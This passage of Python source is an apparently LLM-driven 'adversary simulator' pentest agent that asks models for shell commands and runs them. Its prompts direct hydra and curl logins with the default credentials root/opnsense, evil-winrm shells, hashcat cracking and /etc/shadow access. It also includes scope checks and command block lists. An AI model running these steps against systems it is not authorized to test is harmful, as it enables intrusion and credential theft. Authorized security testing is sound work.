    }


def run(cmd, timeout=90):
    if re.search(r'\bnmap\b.*-p-', cmd):
        timeout = 300
    try:
        p = subprocess.run(["bash", "-c", cmd], capture_output=True, timeout=timeout)
        stdout = (p.stdout or b"").decode("utf-8", errors="replace")
        stderr = (p.stderr or b"").decode("utf-8", errors="replace")
        out = (stdout + stderr).strip()
        return (out or "[sem saida]", p.returncode)
    except subprocess.TimeoutExpired:
        return ("[timeout apos %ds]" % timeout, -1)


def trim(msgs):
    """Mantem o system e as ultimas MAX_HIST mensagens."""
    if len(msgs) > MAX_HIST + 1:
        msgs[:] = [msgs[0]] + msgs[-MAX_HIST:]


def log(entry):
    os.makedirs(os.path.dirname(LOG), exist_ok=True)
    with open(LOG, "a", encoding="utf-8") as f:
        f.write(json.dumps(entry, ensure_ascii=False) + "\n")


def ask_operator(cmd):
    print("\n[?] Comando proposto:")
    print("    %s" % cmd)
    while True:
        a = input("    [Enter]=executar | n=pular | e <cmd>=trocar | r <texto>=redirecionar | q=abortar: ").strip()
        if a == "":
            return ("run", cmd)
        if a == "n":
            return ("skip", None)
        if a == "q":
            return ("quit", None)
        if a.startswith("e "):
            return ("run", a[2:].strip())
        if a.startswith("r "):
            return ("redirect", a[2:].strip())
        print("    opcao invalida")


def build_context(msgs, findings):
    return build_context_v2(msgs, findings)


def build_context_v2(msgs, findings, objective="", plan=None, phase_idx=0, phase_history=None, cmd_history=None):
    """Injeta contexto efemero: objetivo + fase + historico + achados."""
    ctx = msgs[:]
    parts = []

    if objective:
        parts.append("MISSION OBJECTIVE: " + objective)

    if plan and plan.get("phases"):
        phases = plan["phases"]
        if phase_idx < len(phases):
            ph = phases[phase_idx]
            parts.append("\nCURRENT PHASE: %s (%s)" % (ph.get("name", ""), ph.get("mitre_id", "")))
            if ph.get("goals"):
                parts.append("Phase goals: " + " | ".join(ph["goals"][:4]))
            tools = ph.get("tools") or PHASE_TOOLS.get(ph.get("name", "").lower(), [])
            if tools:
                parts.append("Relevant tools: " + ", ".join(tools[:8]))
            know = PHASE_KNOWLEDGE.get(ph.get("name", "").lower())
            if know:
                parts.append("TOOL GUIDANCE:\n" + know)

    if phase_history:
        parts.append("\nCOMPLETED PHASES:")
        for ph in phase_history:
            parts.append("  [DONE] %s: %s" % (ph["name"], ph.get("summary", "")[:100]))

    if findings:
        parts.append("\nRECON FINDINGS SO FAR (already confirmed — do NOT re-run these commands):")
        parts.extend("  • " + f for f in findings[-20:])
        # Target-type hint derived from confirmed open ports
        findings_text = " ".join(findings)
        has_smb  = re.search(r'port 445|microsoft-ds|smb', findings_text, re.I)
        has_kerb = re.search(r'port 88|kerberos', findings_text, re.I)
        has_ldap = re.search(r'port 389|ldap', findings_text, re.I)
        has_http = re.search(r'port 80|port 443|port 8080|port 8443|http', findings_text, re.I)
        has_ssh  = re.search(r'port 22|ssh', findings_text, re.I)
        if has_smb or has_kerb or has_ldap:
            parts.append("\n[TARGET TYPE DETECTED: WINDOWS ACTIVE DIRECTORY]")
            parts.append("→ Use: netexec, enum4linux, kerbrute, impacket-GetNPUsers, evil-winrm")
            parts.append("→ Do NOT use: nikto, gobuster, sqlmap, dirb (no web app confirmed)")
        elif has_http:
            parts.append("\n[TARGET TYPE DETECTED: WEB APPLICATION]")
            parts.append("→ Use: gobuster, nikto, sqlmap, hydra http-post-form")
        elif has_ssh:
            parts.append("\n[TARGET TYPE DETECTED: LINUX/SSH]")
            parts.append("→ Use: hydra ssh, searchsploit openssh, nmap -sV")

    if cmd_history:
        parts.append("\nCOMMANDS ALREADY EXECUTED (do NOT repeat any of these):")
        for c in cmd_history[-10:]:
            parts.append("  ✓ %s" % c)

    if parts:
        ctx.insert(1, {"role": "system", "content": "\n".join(parts)})
    return ctx


def main():
    mode = MODE
    task_parts = []
    for a in sys.argv[1:]:
        if a.startswith("--mode="):
            mode = a.split("=", 1)[1]
        else:
            task_parts.append(a)
    task = " ".join(task_parts)
    if not task:
        print("[ERRO] Especifique um alvo: python3 agent.py 'pentest 10.0.0.5'")
        sys.exit(1)

    findings     = []
    cmd_history  = []
    last_cmd     = None
    loop_warn    = 0
    current_model = MODEL
    plan         = None
    phase_idx    = 0
    phase_history = []
    phase_step   = 0

    print("=== ADVERSARY SIMULATOR | model=%s | mode=%s ===" % (current_model, mode))
    print("Tarefa:", task)
    print("[*] Gerando plano de ataque...")
    plan = generate_plan(task)
    if plan and plan.get("phases"):
        print("[PLANO] %d fases:" % len(plan["phases"]))
        for i, ph in enumerate(plan["phases"]):
            print("  %d. %s (%s)" % (i + 1, ph["name"], ph.get("mitre_id", "")))
        if plan.get("success_criteria"):
            print("[OBJETIVO] %s" % plan["success_criteria"])
    print()

    first_phase = plan["phases"][0]["name"] if plan and plan.get("phases") else "Reconnaissance"
    current_model = route_by_phase(first_phase)
    task_prompt = (task + "\n\nBegin execution immediately. "
                   "Start with %s phase. "
                   "Issue your first shell command using CMD: format right now." % first_phase)
    # Injeta alvo no system message para sobreviver a AUTO-REDIRECT
    _ip_m = re.search(r'\b(\d{1,3}(?:\.\d{1,3}){3})\b', task)
    _dom_m = re.search(r'\b([a-zA-Z0-9-]+\.[a-zA-Z]{2,}(?:\.[a-zA-Z]{2,})?)\b', task)
    _target = _ip_m.group(1) if _ip_m else (_dom_m.group(1) if _dom_m else None)
    # Bloqueia se o alvo extraído for a própria máquina
    if _target and (_LOOPBACK_RE.match(_target)
                    or re.match(r'^(localhost|::1)$', _target, re.I)
                    or _target in _LOCAL_IPS):
        print("[ERRO] Alvo '%s' é a própria máquina. Nunca ataque o host local." % _target)
        print("       IPs locais detectados: %s" % ", ".join(sorted(_LOCAL_IPS)))
        sys.exit(1)
    # Avisa se o alvo está fora do scope.txt
    if _target and not in_scope(_target):
        scope_str = ", ".join(str(n) for n in _SCOPE)
        print("\n[AVISO DE SCOPE] Alvo '%s' está FORA do scope definido em scope.txt (%s)."
              % (_target, scope_str))
        try:
            resp = input("    Confirma ataque fora do scope? [s/N]: ").strip().lower()
        except EOFError:
            resp = "n"
        if resp not in ("s", "sim", "y", "yes"):
            print("[ABORTADO] Alvo fora do scope.")
            sys.exit(1)
        print("[AVISO] Prosseguindo fora do scope por decisão do operador.")
    _sys = SYSTEM + ("\n\nTARGET: %s" % _target if _target else "")
    msgs = [{"role": "system", "content": _sys},
            {"role": "user", "content": task_prompt}]

    _last_exec_cmd = None   # last command executed (for file-analysis routing)
    _last_exec_out = None   # its output

    _FILE_READ_RE_AG = re.compile(
        r'^(cat\s+\S|strings\s+\S|xxd\s+\S|hexdump\s+\S|file\s+\S|'
        r'python3\s+\S+\.py\b|bash\s+\S+\.sh\b|grep\s.*-r\s+/)',
        re.I
    )

    for step in range(1, MAX_STEPS + 1):
        trim(msgs)
        ctx = build_context_v2(msgs, findings, task, plan, phase_idx, phase_history, cmd_history)
        if phase_step >= 7 and plan and plan.get("phases") and phase_idx < len(plan["phases"]):
            _ph_name = plan["phases"][phase_idx].get("name", "this phase")
            ctx[-1] = {"role": "user", "content": ctx[-1]["content"] +
                       ("\n\n[System] You have run %d steps in %s. "
                        "If you gathered enough information, write 'PHASE_COMPLETE: %s' on its own line. "
                        "Otherwise propose the next critical command."
                        % (phase_step, _ph_name, _ph_name))}

        # Route to qwen-cyber when last command was a file/script read needing deep analysis
        _call_model = current_model
        if (_last_exec_cmd and _FILE_READ_RE_AG.search(_last_exec_cmd)
                and _last_exec_out and len(_last_exec_out.splitlines()) > 15):
            _call_model = "qwen-cyber"
            ctx[-1] = {"role": "user", "content": ctx[-1]["content"] +
                       "\n\n[ANÁLISE DE ARQUIVO] Conteúdo de script/config detectado. "
                       "Analise vulnerabilidades, credenciais e caminhos úteis. "
                       "Depois proponha o próximo comando."}
            print("\n[→ qwen-cyber para análise de arquivo: %s]" % _last_exec_cmd[:60])

        out = chat(ctx, _call_model)

        phase_step += 1

        # Auto-avance: 10 passos sem PHASE_COMPLETE → avanca
        if (phase_step >= 10 and plan and plan.get("phases")
                and phase_idx < len(plan["phases"]) - 1):
            cur_phase_name = plan["phases"][phase_idx].get("name", "current phase")
            plan["phases"][phase_idx]["status"] = "done"
            phase_history.append({"name": cur_phase_name, "summary": "[auto] fase concluida apos 10 passos."})
            phase_idx += 1
            phase_step = 0
            new_phase_name = plan["phases"][phase_idx].get("name", "")
            print("\n[AUTO-AVANCE] %s → %s" % (cur_phase_name, new_phase_name))
            msgs.append({"role": "user", "content": "Phase %s complete. Now executing %s phase." % (cur_phase_name, new_phase_name)})
            new_model = route_by_phase(new_phase_name)
            if new_model != current_model:
                print("[→ trocando modelo: %s → %s (~120s)]" % (current_model, new_model))
                current_model = new_model

        # Detecta fake output ANTES de processar PHASE_COMPLETE para evitar avanço prematuro
        _PLAIN_FAKE_RE_PRE = re.compile(
            r'^(?:Output:|Command output:|Starting Nmap\s+\d|Nmap scan report|'
            r'Nmap done:|PORT\s+STATE\s+SERVICE|Host is up|'
            r'\[\+\]\s+RHOST|HYDRA|gobuster\s+v\d|sqlmap\s+\d)',
            re.M | re.I)
        _has_fake_output = (
            (_PLAIN_FAKE_RE_PRE.search(out) and not re.search(r'```', out)) or
            bool(re.findall(r"```(?:\w*\n)?(.*?)```", out, re.S) and
                 any(FAKE_OUT_RE.search(b.group(1).strip()) and "\n" in b.group(1)
                     for b in re.finditer(r"```(?:\w*\n)?(.*?)```", out, re.S)))
        )

        # Detecta transicao de fase via PHASE_COMPLETE na resposta (bloqueado se fake output)
        phase_name, is_complete = detect_phase_from_reply(out)
        if is_complete and phase_name and not _has_fake_output:
            if plan and plan.get("phases") and phase_idx < len(plan["phases"]):
                plan["phases"][phase_idx]["status"] = "done"
            phase_history.append({"name": phase_name, "summary": "Fase concluida."})
            phase_idx = min(phase_idx + 1, len(plan["phases"]) - 1) if plan and plan.get("phases") else phase_idx
            phase_step = 0
            new_model = route_by_phase(phase_name)
            if new_model != current_model:
                print("\n[→ FASE: %s | trocando modelo: %s → %s (~120s)]" % (phase_name, current_model, new_model))
                current_model = new_model

        print("\n[AGENTE %d | %s | fase: %s]\n%s" % (
            step, current_model,
            plan["phases"][phase_idx]["name"] if plan and plan.get("phases") and phase_idx < len(plan["phases"]) else "?",
            out))
        log({"step": step, "ts": time.time(), "role": "assistant", "content": out,
             "model": current_model})

        _FAKE_MSG_AG = (
            "[SISTEMA] Voce simulou output de terminal em vez de propor um comando.\n"
            "REGRA: escreva APENAS o comando a executar — sistema retorna output real.\n"
            "NUNCA simule resultados. Reescreva: proponha UM comando Linux e pare."
        )
        # Detecta fake output em TEXTO PURO (sem backtick)
        _PLAIN_FAKE_RE_AG = re.compile(
            r'^(?:Output:|Command output:|Starting Nmap\s+\d|Nmap scan report|'
            r'Nmap done:|PORT\s+STATE\s+SERVICE|Host is up|'
            r'\[\+\]\s+RHOST|HYDRA|gobuster\s+v\d|sqlmap\s+\d)',
            re.M | re.I
        )
        if _PLAIN_FAKE_RE_AG.search(out) and not re.search(r'```', out):
            print("\n[!] Fake output em texto puro detectado. Corrigindo...")
            msgs.append({"role": "assistant", "content": sanitize_reply(out)})
            msgs.append({"role": "user", "content": _FAKE_MSG_AG})
            last_cmd = None
            continue

        all_blocks = list(re.finditer(r"```(?:\w*\n)?(.*?)```", out, re.S))
        if all_blocks:
            last_content = all_blocks[-1].group(1).strip()
            if "\n" in last_content and FAKE_OUT_RE.search(last_content):
                print("\n[!] Fake output em backtick detectado. Corrigindo...")
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content": _FAKE_MSG_AG})
                last_cmd = None
                continue

        # Detect plain-text context echo (model output starts with PHASE_KNOWLEDGE content)
        if not re.search(r'CMD:|```', out[:400]):
            _first_pt = out.split('\n')[0].strip()
            _PLAIN_ECHO_PT = re.compile(
                r'^(?:Phase goals:|TOOL GUIDANCE:|Sequence:\s+\w|Replace TARGET|'
                r'Already have access|Maintain access after|Avoid detection:|Transfer data out:|'
                r'Demonstrate impact|Gather target data|Example commands:)',
                re.I
            )
            if _PLAIN_ECHO_PT.match(_first_pt):
                print("\n[!] Plain-text context echo — modelo ecoou contexto sem propor comando. Corrigindo...")
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content": (
                    "[SISTEMA] Resposta ecoou contexto de fase sem propor comando. "
                    "Analise o que foi encontrado no alvo e proponha UM comando concreto: CMD: <comando>."
                )})
                last_cmd = None
                continue

        mcmd = re.search(r"^[ \t`*>_#-]*CMD:[ \t]*(.+?)[ \t`*]*$", out, re.M)
        if not mcmd:
            # fallback: modelo usou bloco de backtick — usa o ULTIMO bloco
            if all_blocks:
                candidate = all_blocks[-1].group(1).strip()
                if candidate and "\n" not in candidate:
                    mcmd = type('M', (), {'group': lambda self, n: candidate})()
                elif candidate and "\n" in candidate:
                    _CONTEXT_ECHO_RE = re.compile(
                        r'^(?:Phase\s+\w|KEY FINDINGS|MISSION|CURRENT PHASE|COMMANDS ALREADY|'
                        r'RECON FINDINGS|COMPLETED PHASES|Do NOT|Already (?:have|on)|'
                        r'Maintain\s+access|Avoid\s+detection|Transfer\s+data|Demonstrate\s+impact|'
                        r'Gather\s+|Sequence:|•\s|Start immediately|Output\s+is|If\s+the\s+target)',
                        re.I
                    )
                    _first_block_line = candidate.splitlines()[0].strip()
                    if _CONTEXT_ECHO_RE.search(_first_block_line):
                        print("\n[!] Context-echo detectado — modelo ecoou contexto como codigo. Corrigindo...")
                        msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                        msgs.append({"role": "user", "content": (
                            "[SISTEMA] Voce ecoou o contexto do sistema como bloco de codigo. "
                            "Isso nao e executavel. "
                            "Proponha UM comando Linux real para a fase atual usando CMD: <comando>."
                        )})
                        last_cmd = None
                        continue
                    _PROSE_LINE_RE = re.compile(
                        r'^(?:phase|key\s+findings|mission|current\s+phase|commands\s+already|'
                        r'recon\s+findings|completed|do\s+not|already\s+(?:have|on)|'
                        r'maintain\s+|avoid\s+|transfer\s+|demonstrate\s+|gather\s+|'
                        r'sequence:|•|start\s+immed|note:|replace\s|next\s+command:|'
                        r'output\s+is|if\s+the\s+target|when\s+)',
                        re.I
                    )
                    for line in candidate.splitlines():
                        line = line.strip()
                        if not line or line.startswith("#") or re.match(r"^\s*$", line):
                            continue
                        if _PROSE_LINE_RE.search(line):
                            continue
                        mcmd = type('M', (), {'group': lambda self, n, _l=line: _l})()
                        break
            if not mcmd:
                all_inline = list(re.finditer(r"`([^`\n]{3,80})`", out))
                for _m in reversed(all_inline):
                    _c = _m.group(1).strip()
                    _first = _c.split()[0] if _c.split() else ""
                    _is_prose = ("." in _first or
                                 re.search(r"\b(has|have|is|are|was|were|will|records|found|shows)\b", _c, re.I))
                    if not _is_prose:
                        mcmd = type('M', (), {'group': lambda self, n, _v=_c: _v})()
                        break
        if mcmd:
            cmd = mcmd.group(1).strip().strip("`")
            # Strip "cmd: " prefix que modelos adicionam dentro de backticks
            cmd = re.sub(r'^cmd:\s+', '', cmd, flags=re.I)
            # Decode HTML entities that models sometimes generate in commands
            cmd = cmd.replace('&amp;', '&').replace('&lt;', '<').replace('&gt;', '>').replace('&quot;', '"').replace('&#39;', "'")
            # Reject PHASE_COMPLETE or PHASE_: markers extracted as commands
            if re.match(r'^PHASE_(?:COMPLETE|[A-Z]+):', cmd.strip()):
                print("[sanitize] PHASE marker rejeitado como cmd: %s" % cmd[:60])
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content": "Do not put PHASE_COMPLETE or PHASE_ markers inside CMD: blocks. Propose a real shell command instead."})
                last_cmd = None
                continue
            # Reject literal placeholder XML like <cmd>cmd</cmd>
            if re.match(r'^<\w+>\s*\w+\s*</\w+>$', cmd.strip()):
                print("[sanitize] placeholder XML rejeitado: %s" % cmd[:60])
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content": "Your response contained a literal XML placeholder like <cmd>cmd</cmd> instead of a real command. Provide an actual shell command to execute."})
                last_cmd = None
                continue
            # nmap nao aceita URL — strip http(s)://
            if re.search(r'^nmap\b', cmd):
                cmd = re.sub(r'\bhttps?://', '', cmd)
            # limpa alucinacoes comuns antes de executar
            cmd = re.sub(r'\s+-iL\s+\S+', '', cmd)
            def _redir_ag(m):
                flag, path = m.group(1), m.group(2)
                if not path.startswith(('/tmp/', '/home/', '/var/', '/root/', '/mnt/')):
                    path = '/tmp/' + os.path.basename(path)
                return flag + ' ' + path
            cmd = re.sub(r'(\s+-o[NAGLxs])\s+(\S+)', _redir_ag, cmd)  # nmap/masscan
            cmd = re.sub(r'(\s+-o\s+)(\S+)', _redir_ag, cmd)           # gobuster/ffuf/nikto
            cmd = re.sub(r'\s+--log-file=\S+', '', cmd)
            cmd = re.sub(r'/path/to/\S+', '/tmp/output.txt', cmd)
            cmd = re.sub(r'\s*&\s*$', '', cmd).strip()
            cmd = ' '.join(cmd.split())
            # Rejeita comandos Windows que escaparam da deteccao anterior
            WIN_RE = re.compile(
                r"(%[A-Z_]{2,}%|^echo\s+%|^@echo\b|^systeminfo$|^ipconfig|^netstat\s+/|"
                r"^findstr\b|^tasklist\b|^dir\s|^Get-[A-Z]|\\[A-Z]:\\|^[A-Z]:/|"
                r"^cmd\s+/|^powershell\b|^wmic\b|^reg\s+query|^sc\s+query|"
                r"^format\s+[A-Z]:|^chkdsk\b|^xcopy\b|^attrib\b|^net\s+user\b|^net\s+view\b)",
                re.I)
            if WIN_RE.search(cmd):
                print("\n[!] Windows command rejeitado: %s" % cmd[:60])
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "ERRO: '%s' e um comando Windows. Use APENAS Linux/bash. Reformule." % cmd[:60]})
                last_cmd = None
                continue
            # Bloqueia ataques à própria máquina (loopback ou IP local)
            _self_target = False
            _block_reason = ""
            if _LOOPBACK_RE.search(cmd) or re.search(r'\b(localhost|::1)\b', cmd, re.I):
                _self_target = True
                _block_reason = "loopback/localhost"
            else:
                for _lip in _LOCAL_IPS:
                    if _lip and len(_lip) >= 7 and _lip in cmd:
                        _self_target = True
                        _block_reason = "própria máquina (%s)" % _lip
                        break
            if _self_target:
                print("\n[SEGURANÇA] Alvo %s bloqueado: %s" % (_block_reason, cmd[:60]))
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "SECURITY BLOCK: '%s' targets your own Kali machine (%s). "
                             "NEVER attack your own machine. "
                             "Use the TARGET IP from the mission objective." % (cmd[:80], _block_reason)})
                last_cmd = None
                continue
            # Hard-block: comandos que modificam a própria Kali (qualquer modo, incluindo auto)
            if is_local_danger(cmd):
                print("\n[SEGURANÇA LOCAL] Bloqueado — afeta a própria Kali, não o alvo: %s" % cmd[:60])
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "SECURITY BLOCK: '%s' would modify your local Kali machine, not the remote target. "
                             "These local system commands (user management, crontab, history, shutdown, etc.) "
                             "are FORBIDDEN. If you need to run something on the target, establish a remote shell first. "
                             "Propose a DIFFERENT offensive command against the TARGET IP." % cmd[:80]})
                last_cmd = None
                continue
            # Block post-exploitation commands being run locally instead of on the remote target
            if is_local_recon(cmd):
                _tgt_hint = ("TARGET %s" % _target) if _target else "the remote target"
                print("\n[RECON LOCAL] Bloqueado — comando de post-exploitation rodando na Kali local: %s" % cmd[:60])
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "WRONG HOST: '%s' is running on your LOCAL Kali machine, not on %s. "
                             "Post-exploitation commands like SUID search, sudo -l, and /etc/shadow access "
                             "must run ON THE TARGET via a remote shell. "
                             "First establish access: evil-winrm -i %s -u USERNAME -p PASSWORD "
                             "or ssh user@%s, then run this command through that shell. "
                             "If no creds available yet, go back to credential access phase."
                             % (cmd[:80], _tgt_hint,
                                _target or "TARGET_IP", _target or "TARGET_IP")})
                last_cmd = None
                continue
            # Rejeita <target>, <ip> etc. nao substituidos
            if re.search(r'<(?:target|ip|hostname|your[_\s]ip|rhost|lhost|domain|user|pass(?:word)?)>', cmd, re.I):
                print("\n[!] Placeholder <...> rejeitado: %s" % cmd[:60])
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "Your command contains an unsubstituted placeholder like <target> or <ip>. "
                             "Replace it with the ACTUAL target IP or hostname and try again."})
                last_cmd = None
                continue
            # Rejeita placeholders literais do template
            PLACEHOLDER_RE = re.compile(
                r"^(your_single_shell_command_here|<command>|your_command_here|"
                r"<your_command>|command_here|insert_command_here)$", re.I)
            if PLACEHOLDER_RE.match(cmd.strip()):
                print("\n[!] Placeholder rejeitado como comando: %s" % cmd[:60])
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "You wrote a template placeholder, not a real command. "
                             "Write the actual shell command to run next."})
                last_cmd = None
                continue
            # Rejeita comentarios shell puros
            if re.match(r'^\s*#', cmd):
                print("\n[!] Comentario shell rejeitado como comando: %s" % cmd[:60])
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "That is a shell comment, not a command. Propose an actual executable command."})
                last_cmd = None
                continue
            # Phase-aware block: evil-winrm in Reconnaissance phase is always wrong
            _cur_phase_name = (plan["phases"][phase_idx].get("name", "") if plan and plan.get("phases")
                               and phase_idx < len(plan["phases"]) else "")
            if re.search(r'^evil-winrm\b', cmd) and 'reconnaissance' in _cur_phase_name.lower():
                print("\n[!] evil-winrm em Reconnaissance bloqueado — use netexec/enum4linux/bloodhound-python")
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "[SISTEMA] evil-winrm nao e uma ferramenta de reconhecimento. "
                             "Na fase Reconnaissance use: nmap, enum4linux, bloodhound-python, netexec smb IP -u '' -p ''. "
                             "evil-winrm abre um shell interativo e requer porta 5985 aberta — verifique com nmap -p 5985 TARGET primeiro."})
                last_cmd = None
                continue
            # PRE-SANITIZE: run tool-specific sanitizers BEFORE length rejection so they get first crack
            # strip "Next command:", "Run:", "Execute:", "Command:" prefixes from raw LLM output
            _prefix_m = re.match(r'^(?:Next\s+command|Run|Execute|Command|Suggested\s+command)\s*:\s*', cmd, re.I)
            if _prefix_m:
                cmd = cmd[_prefix_m.end():].strip()
                print("[sanitize/pre] stripped prose prefix → %s" % cmd[:80])
            # replace unexpanded shell variable placeholders with actual target
            if re.search(r'\$(?:TARGET_IP|TARGET_HOST|TARGET|RHOST|LHOST|IP|HOST)\b', cmd) and _target:
                cmd = re.sub(r'\$(?:TARGET_IP|TARGET_HOST|TARGET|RHOST|IP|HOST)\b', _target, cmd)
                print("[sanitize/pre] substituindo placeholder de IP → %s" % cmd[:80])
            # replace wrong-subnet placeholder IPs (192.168.1.x[/cidr]) with actual target
            if _target and _target.startswith('10.10.10.') and re.search(r'192\.168\.1\.\d+', cmd):
                cmd = re.sub(r'192\.168\.1\.\d+(?:[/-]\d+)?', _target, cmd)
                print("[sanitize/pre] substituindo IP errado 192.168.1.x → %s" % _target)
            # hashcat pre-sanitize: rebuild clean command from hallucinated mega-flag soup
            if re.search(r'^hashcat\b', cmd) and len(cmd) > 120:
                _hc_m  = re.search(r'-m\s+(\d+)', cmd)
                _hc_in = re.search(r'hashcat\s+(?:-\S+\s+)*?(\S+\.(?:txt|hash|cap|hccapx))', cmd)
                _hc_wl = re.search(r'(/usr/share/wordlists/\S+)', cmd)
                _hc_m  = _hc_m.group(1)  if _hc_m  else "0"
                _hc_in = _hc_in.group(1) if _hc_in else "/tmp/asrep.txt"
                _hc_wl = _hc_wl.group(1) if _hc_wl else "/usr/share/wordlists/rockyou.txt"
                cmd = "hashcat -m %s %s %s --force" % (_hc_m, _hc_in, _hc_wl)
                print("[sanitize/pre] hashcat: reconstruindo → %s" % cmd)
            # sqlmap: strip obsolete/invalid/dangerous flags
            if re.search(r'^sqlmap\b', cmd):
                cmd = re.sub(r'\s+--identify-waf\b', '', cmd)          # obsolete
                cmd = re.sub(r'\s+--eval\s*=\S+', '', cmd)             # local code exec risk
                cmd = re.sub(r'\s+--eval\s+\S+', '', cmd)
                cmd = re.sub(r'\s+--dbms\s*=\s*\S+', '', cmd)         # strip invalid DBMS (e.g. OPNsense)
                cmd = re.sub(r'\s+--techniques\s*=\s*\S+', '', cmd)    # strip custom technique codes
                cmd = re.sub(r'\s+--time\b=\S+', '', cmd)              # invalid (should be --time-sec)
                cmd = re.sub(r'\s+--time\s+\d+\b', '', cmd)
                cmd = re.sub(r'\s+--os\s*=\s*\S+', '', cmd)
            # hydra: block against https:// targets (OPNsense web needs curl CSRF, not hydra)
            if re.search(r'^hydra\b', cmd) and re.search(r'https?://\S+/\S+', cmd):
                _hyd_ip = re.search(r'https?://([^/\s]+)', cmd)
                _hyd_ip = _hyd_ip.group(1) if _hyd_ip else "TARGET_IP"
                print("[sanitize/pre] hydra: web target detectado — redirecionando para curl CSRF flow")
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "hydra does NOT work against HTTPS web login forms (rc=255: protocol unsupported). "
                             "For OPNsense (%s) use the 3-step curl CSRF flow instead:\n"
                             "  1) curl -sk -c /tmp/oc.txt https://%s/ -o /tmp/ol.html\n"
                             "  2) CSRF=$(grep -oP 'name=\"[A-Za-z0-9]{20,}\" value=\"[^\"]+\"' /tmp/ol.html | head -1 | sed 's/name=\"\\([^\"]*\\)\" value=\"\\([^\"]*\\)\"/\\1=\\2/')\n"
                             "  3) curl -sk -b /tmp/oc.txt -X POST https://%s/ -d \"${CSRF}&usernamefld=root&passwordfld=opnsense\" -L | grep -o '<title>[^<]*</title>'\n"
                             "Propose step 1 now." % (_hyd_ip, _hyd_ip, _hyd_ip)})
                last_cmd = None
                continue
            # hydra: strip repeated flag hallucinations + fix wordlist paths
            if re.search(r'^hydra\b', cmd) and len(cmd) > 150:
                _hyd_proto = re.search(r'\b(ssh|ftp|rdp|smb|telnet|mysql|postgres)://(\S+)', cmd)
                _hyd_L = re.search(r'-L\s+(\S+)', cmd)
                _hyd_P = re.search(r'-P\s+(\S+)', cmd)
                _hyd_l = re.search(r'(?<!\w)-l\s+(\S+)', cmd)
                _hyd_p_pass = re.search(r'(?<!\w)-p\s+(\S+)', cmd)
                if _hyd_proto:
                    _hyd_target = _hyd_proto.group(0)
                    if _hyd_L and _hyd_P:
                        _hyd_clean = "hydra -L %s -P %s -t 4 %s" % (_hyd_L.group(1), _hyd_P.group(1), _hyd_target)
                    elif _hyd_l and _hyd_p_pass:
                        _hyd_clean = "hydra -l %s -p %s %s" % (_hyd_l.group(1), _hyd_p_pass.group(1), _hyd_target)
                    else:
                        _hyd_clean = "hydra -L /usr/share/wordlists/metasploit/unix_users.txt -P /usr/share/wordlists/rockyou.txt -t 4 %s" % _hyd_target
                    if len(cmd) > len(_hyd_clean) + 30:
                        print("[sanitize/pre] hydra: reduzindo alucinacao → %s" % _hyd_clean)
                        cmd = _hyd_clean
            # hydra: fix non-existent wordlist paths
            if re.search(r'^hydra\b', cmd):
                cmd = re.sub(r'/usr/share/wordlists/common\.txt', '/usr/share/wordlists/dirb/common.txt', cmd)
                cmd = re.sub(r'/usr/share/wordlists/password\.txt', '/usr/share/wordlists/rockyou.txt', cmd)
                cmd = re.sub(r'/usr/share/dict/\w+', '/usr/share/wordlists/metasploit/unix_users.txt', cmd)
                cmd = re.sub(r'/usr/share/secrets/\S+', '/usr/share/wordlists/rockyou.txt', cmd)
                cmd = re.sub(r'/usr/share/wordlists/ssh\S*', '/usr/share/wordlists/rockyou.txt', cmd)
            if re.search(r'^nikto\b', cmd) and len(cmd) > 80:
                _nk_host = re.search(r'(https?://\S+|-h\s+\S+)', cmd)
                if _nk_host:
                    _nk_h = _nk_host.group(0)
                    _nk_clean = "nikto -h %s -maxtime 60s" % (_nk_h.split()[-1] if _nk_h.startswith('-h ') else _nk_h)
                else:
                    _ip = re.search(r'(\d+\.\d+\.\d+\.\d+)', cmd)
                    _nk_clean = "nikto -h %s -maxtime 60s" % (_ip.group(1) if _ip else "TARGET_IP")
                if len(cmd) > len(_nk_clean) + 20:
                    print("[sanitize/pre] nikto: reduzindo alucinacao → %s" % _nk_clean)
                    cmd = _nk_clean
            if re.search(r'^gobuster\b', cmd) and len(cmd) > 120:
                _gb_url = re.search(r'(https?://\S+)', cmd)
                _gb_url = _gb_url.group(1).rstrip(';') if _gb_url else "http://TARGET_IP"
                _gb_clean = "gobuster dir -u %s -k -w /usr/share/wordlists/dirb/common.txt -t 20" % _gb_url
                if len(cmd) > len(_gb_clean) + 30:
                    print("[sanitize/pre] gobuster: reduzindo alucinacao → %s" % _gb_clean)
                    cmd = _gb_clean
            if re.search(r'^whatweb\b', cmd) and len(cmd) > 80:
                _ww_url = re.search(r'(https?://\S+)', cmd)
                _ww_url = _ww_url.group(1).rstrip(';') if _ww_url else "http://TARGET_IP"
                _ww_clean = "whatweb --read-timeout 10 -a 3 %s" % _ww_url
                if len(cmd) > len(_ww_clean) + 20:
                    print("[sanitize/pre] whatweb: reduzindo alucinacao → %s" % _ww_clean)
                    cmd = _ww_clean
            # nmap pre-sanitize: strip -iL with script dir, mega --script= list, -sU/-O without root
            if re.search(r'^nmap\b', cmd) and len(cmd) > 120:
                _nm_bad = (re.search(r'-iL\s+\S*nmap\S*', cmd) or
                           cmd.count(',') > 5 and '--script=' in cmd or
                           len(re.findall(r'--script=', cmd)) > 1)
                if _nm_bad:
                    _nm_ip = re.search(r'(\d+\.\d+\.\d+\.\d+)', cmd)
                    _nm_ip = _nm_ip.group(1) if _nm_ip else "TARGET_IP"
                    _nm_ports = re.search(r'-p\s+([\d,]+)', cmd)
